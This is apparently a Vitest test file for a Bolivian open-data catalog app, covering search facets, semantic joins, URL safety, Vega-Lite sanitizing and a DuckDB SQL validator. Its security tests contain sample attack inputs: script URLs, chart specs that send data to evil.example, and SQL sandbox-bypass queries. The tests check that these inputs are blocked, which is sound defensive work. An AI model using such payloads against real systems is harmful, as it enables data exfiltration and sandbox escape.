import { describe, expect, it } from "vitest";
import { describeChartKindEs, formatCompactEs } from "../../components/PreprocessedPaperChart";
import { describeAccessTier } from "../dataspaceLabels";
import { buildClientSnippets, buildCursorDeepLink, buildVsCodeDeepLink } from "../mcpLinks";
import { isSafeHttpsUrl } from "../urlSafety";
import {
  CatalogSearchEngine,
  classifyVariableDimension,
  computeLifecycleState,
  extractNodeIdentifierSearchFields,
  foldSpanish,
  humanizeIdentifierFallbackEs,
  normalizeDriftBucket,
  VariableSearchEngine,
} from "../searchEngine";
import {
  decodeShareState,
  encodeShareState,
  extractViewSpecFromDoc,
  isAllowedPublicL0Url,
  isLikelyCorsFriendlyUrl,
  sanitizeVegaLiteSpec,
  serializeViewToOdknMarkdown,
} from "../viewContract";
import { validateSafeSql } from "../duckdbRuntime";
import { escapeHtml, isSafeHttpUrl } from "../urlSafety";
import type {
  AttributionsIndex,
  BundleSummaryRow,
  CatalogNodeRow,
  CatalogVariableRow,
} from "../../types/catalog";

const SAMPLE_BUNDLES: BundleSummaryRow[] = [
  {
    bundle_slug: "bcb-semanal",
    bundle_id: "did:web:datos.bo:bcb-semanal",
    title: "Reservas Internacionales BCB",
    description: "Indicadores semanales de reservas y liquidez del Banco Central de Bolivia.",
    base_uri: "https://datos.bo/bundles/bcb-semanal",
    did: "did:web:datos.bo:bcb-semanal",
    concept_count: 3,
    dataset_count: 1,
    variable_count: 5,
    crosswalk_count: 0,
    verified_count: 0,
    signed_count: 0,
    tlp_clear_count: 3,
    tlp_green_count: 0,
    restricted_tier_count: 0,
  },
];

const SAMPLE_NODES: CatalogNodeRow[] = [
  {
    node_key: "bcb-semanal:dataset",
    bundle_slug: "bcb-semanal",
    concept_id: "dataset",
    rel_path: "dataset.md",
    title: "Evolución de Reservas Internacionales",
    summary: "Serie histórica semanal de divisas y oro del BCB.",
    okf_type: "Dataset",
    odkn_category: "data",
    status: "active",
    effective_tlp: "TLP:CLEAR",
    access_rights: "PUBLIC",
    access_tier_hint: "L0",
    access_kinds_pipe: "tabular-descriptor",
    auth_schemes_pipe: "",
    has_odrl_policy: false,
    allow_external_llm_context: true,
    trust_tier: "discovery",
    crypto_tier: "none",
    crypto_verified: false,
    origin_verified: false,
    primary_signer_role: null,
    primary_signer_subject: null,
    is_stale: false,
    drift_status: "none",
    primary_media_type: "text/csv",
    temporal_start: "2015-01-01",
    temporal_end: null,
    periodicity: "P1W",
    bbox_west: null,
    bbox_south: null,
    bbox_east: null,
    bbox_north: null,
    tags_pipe: "economia|reservas",
    doc_pack: "packs/docs-bcb-semanal-000.json",
    preview_pack: null,
  },
  {
    node_key: "bcb-semanal:views/evolucion_rin",
    bundle_slug: "bcb-semanal",
    concept_id: "views/evolucion_rin",
    rel_path: "views/evolucion_rin.md",
    title: "Vista Reservas BCB",
    summary: "Gráfica semanal de evolución de RIN.",
    okf_type: "View",
    odkn_category: "computation",
    status: "active",
    effective_tlp: "TLP:CLEAR",
    access_rights: "PUBLIC",
    access_tier_hint: "L0",
    access_kinds_pipe: "",
    auth_schemes_pipe: "",
    has_odrl_policy: false,
    allow_external_llm_context: true,
    trust_tier: "discovery",
    crypto_tier: "none",
    crypto_verified: false,
    origin_verified: false,
    primary_signer_role: null,
    primary_signer_subject: null,
    is_stale: false,
    drift_status: "none",
    primary_media_type: null,
    temporal_start: null,
    temporal_end: null,
    periodicity: null,
    bbox_west: null,
    bbox_south: null,
    bbox_east: null,
    bbox_north: null,
    tags_pipe: "bcb|economia",
    doc_pack: "packs/docs-bcb-semanal-000.json",
    preview_pack: null,
  },
];

describe("CatalogSearchEngine (Spanish Typesense-like search + facets)", () => {
  it("folds Spanish diacritics and searches across bundles and concepts with type facets", () => {
    expect(foldSpanish("Evolución Económica Ñ")).toBe("evolucion economica n");
    const engine = new CatalogSearchEngine(SAMPLE_BUNDLES, SAMPLE_NODES);

    const res = engine.search("evolucion");
    expect(res.total).toBe(2);
    expect(res.facets.entity_type["Dataset"]).toBe(1);
    expect(res.facets.entity_type["View"]).toBe(1);

    const onlyViews = engine.search("evolucion", { entityType: "View" });
    expect(onlyViews.total).toBe(1);
    expect(onlyViews.hits[0].entity_type).toBe("View");
    expect(onlyViews.hits[0].route).toBe("/paquetes/bcb-semanal/views/evolucion_rin");

    const byTag = engine.search("", { tag: "reservas" });
    expect(byTag.total).toBe(1);
    expect(byTag.hits[0].id).toBe("concept:bcb-semanal:dataset");

    const bundleHit = engine.search("liquidez", { entityType: "Bundle" });
    expect(bundleHit.total).toBe(1);
    expect(bundleHit.hits[0].kind).toBe("bundle");
    expect(bundleHit.hits[0].route).toBe("/paquetes/bcb-semanal");
    expect(bundleHit.hits[0].allow_llm).toBe(true);
  });

  it("distinguishes 3-state drift buckets (ok, unknown, drift) and supports OpenAlex author+role + declared/observed completeness filters", () => {
    expect(normalizeDriftBucket("ok")).toBe("ok");
    expect(normalizeDriftBucket("unknown")).toBe("unknown");
    expect(normalizeDriftBucket(null)).toBe("unknown");
    expect(normalizeDriftBucket("drifted")).toBe("drift");
    expect(normalizeDriftBucket("network_error")).toBe("drift");

    const profiledNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "bcb-semanal:dataset",
      drift_status: "ok",
      bbox_west: -69.6,
      bbox_south: -22.9,
      bbox_east: -57.5,
      bbox_north: -9.7,
    };
    const unprofiledView: CatalogNodeRow = {
      ...SAMPLE_NODES[1],
      drift_status: "unknown",
    };
    const driftedNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "bcb-semanal:old",
      concept_id: "old",
      title: "Serie Antigua",
      is_stale: true,
      drift_status: "drifted",
      preview_pack: "packs/previews-bcb-semanal-000.json",
    };

    const attributionsIndex: AttributionsIndex = {
      generated_at: "2026-12-08T00:00:00Z",
      by_node: {
        "bcb-semanal:dataset": {
          attributions: [
            { name: "BCB", role: "publisher", uri: "https://www.bcb.gob.bo" },
            { name: "DataUMSA", role: "curator" },
          ],
          has_contract: true,
          has_observed_profile: true,
          has_classification: true,
          direct_l0: true,
        },
        "bcb-semanal:views/evolucion_rin": {
          attributions: [{ name: "DataUMSA", role: "curator" }],
          has_contract: false,
          has_observed_profile: false,
          has_classification: false,
          direct_l0: false,
        },
      },
      by_bundle: {
        "bcb-semanal": [
          { name: "BCB", role: "publisher", uri: "https://www.bcb.gob.bo" },
          { name: "DataUMSA", role: "curator" },
        ],
      },
    };

    const engine = new CatalogSearchEngine(
      SAMPLE_BUNDLES,
      [profiledNode, unprofiledView, driftedNode],
      [{ bundle_id: "bcb-semanal", errors: 0, warnings: 2, ok: true }],
      attributionsIndex
    );

    const all = engine.search("");
    expect(all.facets.authors["BCB"]).toBeGreaterThanOrEqual(2);
    expect(all.facets.roles["publisher"]).toBeGreaterThanOrEqual(2);
    expect(all.facets.roles["curator"]).toBeGreaterThanOrEqual(3);
    expect(all.facets.declared_counts.hasContract).toBeGreaterThanOrEqual(1);
    expect(all.facets.observed_counts.hasObservedProfile).toBeGreaterThanOrEqual(1);

    // 3-state drift filter
    expect(engine.search("", { driftBucket: "ok", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { driftBucket: "unknown", entityType: "View" }).total).toBe(1);
    expect(engine.search("", { driftBucket: "drift", entityType: "Dataset" }).total).toBe(1);

    // OpenAlex author + role filter
    expect(engine.search("", { author: "BCB", role: "publisher", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { author: "DataUMSA", role: "curator", entityType: "View" }).total).toBe(1);
    expect(engine.search("", { author: "BCB", role: "curator", entityType: "Dataset" }).total).toBe(0);

    // Separated Declared vs Observed completeness filters
    expect(engine.search("", { hasContract: true, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { hasClassification: true, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { directL0: true, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { hasBbox: true, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { hasObservedProfile: true, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { validationStatus: "warnings" }).total).toBe(4);
    expect(engine.search("", { validationStatus: "clean" }).total).toBe(0);
    expect(engine.search("", { freshness: "stale", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { hasPreview: true, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { hasTemporal: true, entityType: "Dataset" }).total).toBe(2);
  });

  it("filters global variables by classification link", () => {
    const vars: CatalogVariableRow[] = [
      {
        variable_row_key: "k1",
        bundle_slug: "bo-mortalidad",
        owner_node_key: "bo-mortalidad:dataset",
        owner_concept_id: "dataset",
        contract_path: "datapackage.yaml",
        contract_standard: "tableschema/datapackage",
        resource_name: "mortalidad",
        field_name: "cod_ine",
        field_type: "string",
        required: true,
        title: "Código Municipal INE",
        description: "Código DPA municipal",
        variable_node_key: "bo-mortalidad:variables/cod_ine",
        classification_node_key: "ine-dpa:municipios",
        effective_tlp: "TLP:CLEAR",
      },
    ];
    const ve = new VariableSearchEngine(vars);
    expect(ve.search("codigo", { onlyClassified: true })).toHaveLength(1);
    expect(ve.search("codigo", { classificationKey: "ine-dpa:municipios" })).toHaveLength(1);
    expect(ve.search("codigo", { dimension: "classification" })).toHaveLength(1);
    expect(ve.search("codigo", { dimension: "temporal" })).toHaveLength(0);
    expect(ve.search("codigo", { fieldType: "string" })).toHaveLength(1);
    expect(ve.search("codigo", { fieldType: "integer" })).toHaveLength(0);
    expect(ve.search("codigo", { bundleSlug: "bcb-semanal" })).toHaveLength(0);

    // Multi-dimension classification beyond INE DPA (including snake_case & int/bigint)
    expect(
      classifyVariableDimension({
        ...vars[0],
        classification_node_key: null,
        field_name: "denuncia_fecha_hora",
        field_type: "string",
      })
    ).toBe("temporal");
    expect(
      classifyVariableDimension({
        ...vars[0],
        classification_node_key: null,
        field_name: "M212A_MES",
        field_type: "string",
      })
    ).toBe("temporal");
    expect(
      classifyVariableDimension({
        ...vars[0],
        classification_node_key: null,
        field_name: "hecho_departamento",
        field_type: "string",
      })
    ).toBe("geo");
    expect(
      classifyVariableDimension({
        ...vars[0],
        classification_node_key: null,
        field_name: "total_casos",
        field_type: "bigint",
      })
    ).toBe("numeric");
  });

  it("filters by temporality (yearFrom/yearTo, periodicity) and lifecycle state (live, snapshot, stale, archived)", () => {
    expect(
      computeLifecycleState({ status: "active", is_stale: false, temporal_start: "2015-01-01", temporal_end: null, periodicity: "P1W" })
    ).toBe("live");
    expect(
      computeLifecycleState({ status: "active", is_stale: false, temporal_start: "2024-01-01", temporal_end: "2024-12-31", periodicity: "P1M" })
    ).toBe("snapshot");
    expect(
      computeLifecycleState({ status: "active", is_stale: true, temporal_start: "2020-01-01", temporal_end: null, periodicity: "P1M" })
    ).toBe("stale");
    expect(
      computeLifecycleState({ status: "deprecated", is_stale: false, temporal_start: "2010-01-01", temporal_end: "2015-12-31", periodicity: null })
    ).toBe("archived");

    const liveNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "bcb-semanal:live",
      temporal_start: "2015-01-01",
      temporal_end: null,
      periodicity: "P1W",
      status: "active",
      is_stale: false,
    };
    const snapshotNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "bcb-semanal:censo2012",
      title: "Corte 2012",
      temporal_start: null,
      temporal_end: "2012-12-31",
      periodicity: null,
      status: "active",
      is_stale: false,
    };
    const archivedNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "bcb-semanal:legacy",
      title: "Serie Archivada",
      temporal_start: "2008-01-01",
      temporal_end: "2010-12-31",
      periodicity: null,
      status: "archived",
      is_stale: false,
    };

    const engine = new CatalogSearchEngine(SAMPLE_BUNDLES, [liveNode, snapshotNode, archivedNode]);
    expect(engine.search("", { lifecycle: "live", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { lifecycle: "snapshot", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { lifecycle: "archived", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { periodicity: "P1W", entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { yearFrom: 2018, entityType: "Dataset" }).total).toBe(1);
    expect(engine.search("", { yearFrom: 2011, yearTo: 2013, entityType: "Dataset" }).total).toBe(1);
    // Null temporal_start with temporal_end=2012 must NOT match yearTo=2010
    expect(engine.search("", { yearTo: 2010, entityType: "Dataset" }).total).toBe(1);
    // Inverted range returns 0
    expect(engine.search("", { yearFrom: 2024, yearTo: 2015, entityType: "Dataset" }).total).toBe(0);
    // year_bounds must remain full available range even when yearFrom/yearTo are active
    const filteredBounds = engine.search("", {
      entityType: "Dataset",
      yearFrom: 2018,
      yearTo: 2024,
    }).facets.year_bounds;
    expect(filteredBounds).toEqual({ min: 2008, max: 2015 });
  });

  it("enforces safe HTTP(S) URLs and HTML escaping for tooltips/external links", () => {
    expect(isSafeHttpUrl("https://datos.bo/info")).toBe(true);
    expect(isSafeHttpUrl("http://example.org")).toBe(true);
    expect(isSafeHttpUrl("javascript:alert(1)")).toBe(false);
    expect(isSafeHttpUrl("data:text/html,<script>alert(1)</script>")).toBe(false);
    expect(escapeHtml(`<a href="x">A & 'B'</a>`)).toBe(
      "&lt;a href=&quot;x&quot;&gt;A &amp; &#39;B&#39;&lt;/a&gt;"
    );
  });

  it("indexes concept_id, rel_path, and node_key tokens exclusively in background search fields while keeping Layer-1 titles/aliases jargon-free and prototype-safe", () => {
    const extraBundles: BundleSummaryRow[] = [
      ...SAMPLE_BUNDLES,
      {
        ...SAMPLE_BUNDLES[0],
        bundle_slug: "meteorologia-bolivia",
        bundle_id: "did:web:datos.bo:meteorologia-bolivia",
        title: "Meteorología Bolivia (SENAMHI)",
        description: "Observaciones meteorológicas diarias por estación y provincia.",
      },
      {
        ...SAMPLE_BUNDLES[0],
        bundle_slug: "air-quality-lapaz",
        bundle_id: "did:web:datos.bo:air-quality-lapaz",
        title: "Calidad del Aire La Paz",
        description: "Monitoreo atmosférico municipal.",
      },
      {
        ...SAMPLE_BUNDLES[0],
        bundle_slug: "constructor",
        bundle_id: "did:web:datos.bo:constructor",
        title: "",
        description: "Paquete sintético con clave en Object.prototype.",
      },
    ];

    const nameProvinceNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "meteorologia-bolivia:variables/name_province",
      bundle_slug: "meteorologia-bolivia",
      concept_id: "variables/name_province",
      rel_path: "variables/name_province.md",
      title: "Nombre de Provincia (meteorologia-bolivia)",
      summary:
        "Variable local enlazada a provincias del clasificador territorial oficial.",
      okf_type: "Variable",
      tags_pipe: "dpa|ine|provincias|variable",
    };

    const airFlagsNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "air-quality-lapaz:classifications/banderas_calidad",
      bundle_slug: "air-quality-lapaz",
      concept_id: "classifications/banderas_calidad",
      rel_path: "classifications/banderas_calidad.md",
      title: "Banderas de Validación Atmosférica",
      summary: "Códigos operativos de estaciones automáticas.",
      okf_type: "Classification",
      tags_pipe: "aire|lapaz",
    };

    const emptyTitleJargonNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "meteorologia-bolivia:variables/drift_status_bbox",
      bundle_slug: "meteorologia-bolivia",
      concept_id: "variables/drift_status_bbox",
      rel_path: "variables/drift_status_bbox.md",
      title: "",
      summary: "Indicador sintético sin título declarado.",
      okf_type: "Variable",
      tags_pipe: "clima",
    };

    const protoCollisionNode: CatalogNodeRow = {
      ...SAMPLE_NODES[0],
      node_key: "constructor:variables/toString",
      bundle_slug: "constructor",
      concept_id: "variables/toString",
      rel_path: "variables/toString.md",
      title: "Variable con Claves de Prototipo",
      summary: "Verifica seguridad de Object.hasOwn en facetas e índices.",
      okf_type: "Variable",
      tags_pipe: "proto",
    };

    const attributionsIndex: AttributionsIndex = {
      generated_at: "2026-12-28T00:00:00Z",
      by_node: {},
      by_bundle: {},
    };

    const extracted = extractNodeIdentifierSearchFields(nameProvinceNode);
    expect(extracted.tokensText.split(" ")).toEqual(
      expect.arrayContaining(["meteorologia", "bolivia", "variables", "name", "province"])
    );
    expect(humanizeIdentifierFallbackEs("variables/drift_status_bbox.md")).not.toMatch(
      /drift_status|bbox|_/i
    );

    const engine = new CatalogSearchEngine(
      extraBundles,
      [...SAMPLE_NODES, nameProvinceNode, airFlagsNode, emptyTitleJargonNode, protoCollisionNode],
      [],
      attributionsIndex
    );

    // 1. /catalogo MiniSearch matches snake_case leaf, relative path, and full node_key without hardcoding
    const leafHits = engine.search("name_province", { kind: "concept" });
    expect(leafHits.total).toBe(1);
    expect(leafHits.hits[0].route).toBe(
      "/paquetes/meteorologia-bolivia/variables/name_province"
    );
    expect(leafHits.hits[0].aliases).toEqual([]);

    const relHits = engine.search("variables/name_province", { kind: "concept" });
    expect(relHits.total).toBe(1);
    expect(relHits.hits[0].node?.node_key).toBe(
      "meteorologia-bolivia:variables/name_province"
    );

    const keyHits = engine.search("meteorologia-bolivia:variables/name_province", {
      kind: "concept",
    });
    expect(keyHits.total).toBe(1);
    expect(keyHits.hits[0].node?.node_key).toBe(
      "meteorologia-bolivia:variables/name_province"
    );

    // Multi-bundle generality check on a second independent snake_case concept_id
    const flagsHits = engine.search("banderas_calidad", { kind: "concept" });
    expect(flagsHits.total).toBe(1);
    expect(flagsHits.hits[0].route).toBe(
      "/paquetes/air-quality-lapaz/classifications/banderas_calidad"
    );

    // 2. Omnibox ⌘K matches identifier tokens without setting matchedAlias or leaking snake_case
    const omniLeaf = engine.searchOmnibox("name_province");
    expect(omniLeaf.length).toBeGreaterThanOrEqual(1);
    expect(omniLeaf[0].route).toBe(
      "/paquetes/meteorologia-bolivia/variables/name_province"
    );
    expect(omniLeaf[0].title).toBe("Nombre de Provincia (meteorologia-bolivia)");
    expect(omniLeaf[0].matchedAlias).toBeUndefined();
    expect(omniLeaf[0].badgeText).toContain(" · Variable estadística");

    const omniPath = engine.searchOmnibox("variables/name_province");
    expect(omniPath[0].route).toBe(
      "/paquetes/meteorologia-bolivia/variables/name_province"
    );
    expect(omniPath[0].matchedAlias).toBeUndefined();

    // 3. Synthetic empty-title node fallback is humanized and scrubbed of Layer-1 technical jargon
    const emptyTitleHit = engine.searchOmnibox("drift_status_bbox");
    expect(emptyTitleHit.length).toBe(1);
    expect(emptyTitleHit[0].title).not.toMatch(/drift_status|\bdrift\b|\bbbox\b|_/i);

    // 4. Object.prototype keys ("constructor", "toString") produce exact numeric facet counts without TypeError
    const protoSearch = engine.search("", { kind: "concept" });
    expect(protoSearch.facets.bundle_slug["constructor"]).toBe(1);
  });
});

describe("viewContract security & round-trip", () => {
  it("blocks localhost, non-HTTPS, and non-catalog URLs", () => {
    const allowed = new Set(["https://raw.githubusercontent.com/mauforonda/bcb_semanal/master/reservas.csv"]);
    expect(isAllowedPublicL0Url("https://raw.githubusercontent.com/mauforonda/bcb_semanal/master/reservas.csv", allowed)).toBe(true);
    expect(isAllowedPublicL0Url("http://127.0.0.1:8080/secret.csv", allowed)).toBe(false);
    expect(isAllowedPublicL0Url("https://evil.example/data.csv", allowed)).toBe(false);
  });

  it("strips data.url, datasets, and href channels recursively across nested Vega-Lite specs", () => {
    const { spec, error } = sanitizeVegaLiteSpec(
      JSON.stringify({
        data: { url: "https://evil.example/beacon.json" },
        datasets: { secret: [{ x: 1 }] },
        layer: [
          {
            data: { url: "https://evil.example/layer.json" },
            mark: { type: "bar", href: "javascript:alert(1)" },
            encoding: {
              x: { field: "a", type: "nominal" },
              href: { field: "link" },
            },
          },
        ],
        transform: [{ lookup: "id", from: { data: { url: "https://evil.example/lu.csv" }, key: "id" } }],
      })
    );
    expect(error).toBeNull();
    expect(spec?.data).toEqual({ name: "table" });
    expect(spec?.datasets).toBeUndefined();
    const layer0 = (spec?.layer as Record<string, unknown>[])[0];
    expect((layer0.data as Record<string, unknown>).url).toBeUndefined();
    expect((layer0.mark as Record<string, unknown>).href).toBeUndefined();
    expect((layer0.encoding as Record<string, unknown>).href).toBeUndefined();
    const tr0 = (spec?.transform as Record<string, unknown>[])[0];
    expect(((tr0.from as Record<string, unknown>).data as Record<string, unknown>).url).toBeUndefined();

    // Block mark: "image" and strip encoding.url / mark.url anywhere
    const imgBlocked = sanitizeVegaLiteSpec(
      JSON.stringify({
        mark: "image",
        encoding: { url: { expr: "'https://evil.example/?d=' + datum.x" } },
      })
    );
    expect(imgBlocked.spec).toBeNull();
    expect(imgBlocked.error).toContain("image");

    const imgObjBlocked = sanitizeVegaLiteSpec(
      JSON.stringify({
        layer: [{ mark: { type: "image", url: "https://evil.example/p.png" } }],
      })
    );
    expect(imgObjBlocked.spec).toBeNull();
    expect(imgObjBlocked.error).toContain("image");
  });

  it("detects .zip with query parameters in isLikelyCorsFriendlyUrl", () => {
    expect(isLikelyCorsFriendlyUrl("https://raw.githubusercontent.com/org/repo/main/a.zip?dl=1").ok).toBe(false);
    expect(isLikelyCorsFriendlyUrl("https://raw.githubusercontent.com/org/repo/main/a.parquet").ok).toBe(true);
  });

  it("serializes ODKN View Markdown and round-trips compressed share URLs including join metadata", async () => {
    const view = {
      title: "Vista BCB",
      description: "Resumen semanal",
      sourceNodeKey: "bcb-semanal:dataset",
      joinNodeKey: "ine-dpa:departamentos",
      joinOn: "ine-dpa:departamentos",
      sql: "SELECT * FROM dataset LIMIT 10;",
      vegaLite: '{"mark":"line"}',
      geojson: "",
      sourceUrl: "",
    };
    const md = serializeViewToOdknMarkdown(view);
    expect(md).toContain("type: View");
    expect(md).toContain("-- source: bcb-semanal:dataset");
    expect(md).toContain("-- right: ine-dpa:departamentos");
    expect(md).toContain("-- classification: ine-dpa:departamentos");
    expect(md).toContain("```vega-lite");

    const extracted = extractViewSpecFromDoc(
      {
        title: "Vista BCB",
        code_blocks: [
          {
            lang: "sql",
            ordinal: 0,
            code: "-- source: delitos-fiscalia:dataset (skos:closeMatch)\n-- right: ine-dpa:departamentos (skos:exactMatch)\n-- classification: ine-dpa:departamentos (mode=crosswalk)\nSELECT 1;",
          },
        ],
      } as unknown as DocItem,
      "Fallback"
    );
    expect(extracted.sourceNodeKey).toBe("delitos-fiscalia:dataset");
    expect(extracted.joinNodeKey).toBe("ine-dpa:departamentos");
    expect(extracted.joinOn).toBe("ine-dpa:departamentos");

    const encoded = await encodeShareState(view);
    const decoded = await decodeShareState(encoded);
    expect(decoded.title).toBe("Vista BCB");
    expect(decoded.sql).toBe(view.sql);
    expect(decoded.joinNodeKey).toBe("ine-dpa:departamentos");
    expect(decoded.joinOn).toBe("ine-dpa:departamentos");
  });

  it("blocks DuckDB SQL sandbox bypasses while preserving -- inside string literals & CTEs", () => {
    const allowed = new Set(["dataset", "ine_dpa", "delitos_fiscalia", "cw_left"]);
    expect(validateSafeSql("-- source: x\nSELECT 'N/A -- sin dato' AS note FROM dataset LIMIT 5;", allowed)).toContain(
      "'N/A -- sin dato'"
    );
    expect(validateSafeSql("WITH cte AS (SELECT * FROM dataset) SELECT * FROM cte", allowed)).toContain("WITH cte");

    // Table functions, metadata leaks, dynamic SQL
    expect(() => validateSafeSql("SELECT * FROM read_csv_auto('https://evil.example/x.csv')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM read_json_auto('a.json')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM parquet_scan('https://evil.example/x.parquet')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM query('SELECT 1')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM query_table('dataset')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM duckdb_settings()", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT current_setting('access_mode') FROM dataset", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM sniff_csv('a.csv')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM glob('*')", allowed)).toThrow();

    // Replacement scans (direct, comma-join, double-quoted URL, dollar-quoted)
    expect(() => validateSafeSql("SELECT * FROM 'https://evil.example/x.csv'", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM dataset, 'https://evil.example/x.csv'", allowed)).toThrow();
    expect(() => validateSafeSql('SELECT * FROM "https://evil.example/x.csv"', allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM $$https://evil.example/x.csv$$", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM unregistered_table", allowed)).toThrow();

    // Valid EXTRACT/TRIM/SUBSTRING FROM expressions, scientific notation, ->/->>, nested CTEs, list/struct ON
    expect(validateSafeSql("SELECT EXTRACT(YEAR FROM fecha), TRIM(BOTH ' ' FROM nombre) FROM dataset", allowed)).toContain("EXTRACT");
    expect(validateSafeSql("SELECT 1e-5, col->>'k' FROM dataset WHERE val >= 2.5E+3", allowed)).toContain("1e-5");
    expect(validateSafeSql("SELECT * FROM (WITH c AS (SELECT * FROM dataset) SELECT * FROM c) t", allowed)).toContain("WITH c");
    expect(validateSafeSql("SELECT * FROM dataset a JOIN ine_dpa b ON a.x IN ['a', 'b']", allowed)).toContain("[ 'a' , 'b' ]");

    // Round-3 P0: DuckDB TABLE / DESCRIBE / SUMMARIZE / PIVOT / UNPIVOT / SHOW & dot-member .where bypass
    expect(() => validateSafeSql("SELECT * FROM (TABLE 'https://evil.example/x.csv')", allowed)).toThrow();
    expect(() => validateSafeSql("WITH t AS (TABLE 'https://evil.example/x.csv') SELECT * FROM t", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT id FROM dataset UNION ALL TABLE 'https://evil.example/x.csv'", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM (DESCRIBE 'https://evil.example/x.csv')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM (SUMMARIZE 'https://evil.example/x.csv')", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM (PIVOT 'https://evil.example/x.csv' ON a USING count(*))", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM (UNPIVOT 'https://evil.example/x.csv' ON a)", allowed)).toThrow();
    expect(() => validateSafeSql("SELECT * FROM (SHOW ALL TABLES)", allowed)).toThrow();
    expect(() =>
      validateSafeSql("SELECT * FROM dataset a JOIN dataset b ON {'where': 1}.where = 1, 'https://evil.example/x.csv'", allowed)
    ).toThrow();

    // Semicolon breakout & DDL/PRAGMA
    expect(() =>
      validateSafeSql("SELECT * FROM dataset) AS _x; CREATE TABLE pwn AS SELECT 1; SELECT * FROM (SELECT * FROM pwn", allowed)
    ).toThrow();
    expect(() => validateSafeSql("PRAGMA database_list", allowed)).toThrow();
  });

  it("coerces non-string fields safely in decodeShareState", async () => {
    const raw = btoa(JSON.stringify({ t: 123, q: ["bad"], k: "ine-dpa:departamentos" }))
      .replace(/\+/g, "-")
      .replace(/\//g, "_")
      .replace(/=+$/, "");
    const decoded = await decodeShareState(raw);
    expect(decoded.title).toBe("Vista compartida");
    expect(decoded.sql).toBe("");
    expect(decoded.sourceNodeKey).toBe("ine-dpa:departamentos");
  });
});

import {
  buildJoinSql,
  extractSharedConcepts,
  findJoinSuggestions,
  resolveDistributionUrlForResource,
} from "../semanticJoins";
import type { CatalogEdgeRow, DocItem, PreviewItem } from "../../types/catalog";

describe("semanticJoins (domain-agnostic exact, crosswalk & closeMatch guards)", () => {
  const makeNode = (
    node_key: string,
    bundle_slug: string,
    title: string,
    okf_type = "Dataset"
  ): CatalogNodeRow => ({
    ...SAMPLE_NODES[0],
    node_key,
    bundle_slug,
    concept_id: node_key.split(":")[1] || "dataset",
    title,
    okf_type,
  });

  const nodes: CatalogNodeRow[] = [
    makeNode("ine-dpa:departamentos", "ine-dpa", "Departamentos de Bolivia", "Classification"),
    makeNode("ine-dpa:crosswalks/nombres_a_ine", "ine-dpa", "Nombres a INE", "Crosswalk"),
    makeNode("financial-entities:dataset", "financial-entities", "Entidades Financieras"),
    makeNode("delitos-fiscalia:dataset", "delitos-fiscalia", "Delitos Fiscalía"),
    makeNode("oil-stations:dataset", "oil-stations", "Estaciones de Servicio"),
    makeNode("universities-institutes:dataset", "universities-institutes", "Universidades e Institutos"),
  ];

  const makeVar = (
    owner_node_key: string,
    resource_name: string,
    field_name: string,
    field_type: string,
    variable_node_key: string
  ): CatalogVariableRow => ({
    variable_row_key: `${owner_node_key}:${field_name}`,
    bundle_slug: owner_node_key.split(":")[0],
    owner_node_key,
    owner_concept_id: "dataset",
    contract_path: "datapackage.json",
    contract_standard: "tableschema/datapackage",
    resource_name,
    field_name,
    field_type,
    required: true,
    title: field_name,
    description: "",
    variable_node_key,
    classification_node_key: "ine-dpa:departamentos",
    effective_tlp: "TLP:CLEAR",
  });

  const vars: CatalogVariableRow[] = [
    makeVar("ine-dpa:departamentos", "departamentos", "codigo_ine", "string", "ine-dpa:variables/codigo_ine"),
    makeVar("financial-entities:dataset", "financial_entities", "cod_departamento", "integer", "financial-entities:variables/cod_departamento"),
    makeVar("delitos-fiscalia:dataset", "delitos", "hecho_departamento", "string", "delitos-fiscalia:variables/hecho_departamento"),
    makeVar("oil-stations:dataset", "oil_stations", "id_departamento", "integer", "oil-stations:variables/id_departamento"),
    makeVar("universities-institutes:dataset", "institutos_carreras", "DEPARTAMENTO ID", "integer", "universities-institutes:variables/departamento_id"),
  ];

  const edges: CatalogEdgeRow[] = [
    {
      edge_id: "e1",
      bundle_slug: "ine-dpa",
      source_node_key: "ine-dpa:variables/codigo_ine",
      edge_kind: "semantic",
      predicate: "skos:exactMatch",
      target_kind: "internal",
      target_node_key: "ine-dpa:departamentos",
      target_iri: null,
      target_label: null,
    },
    {
      edge_id: "e2a",
      bundle_slug: "financial-entities",
      source_node_key: "financial-entities:variables/cod_departamento",
      edge_kind: "relation",
      predicate: "dct:conformsTo",
      target_kind: "sibling_bundle",
      target_node_key: "ine-dpa:departamentos",
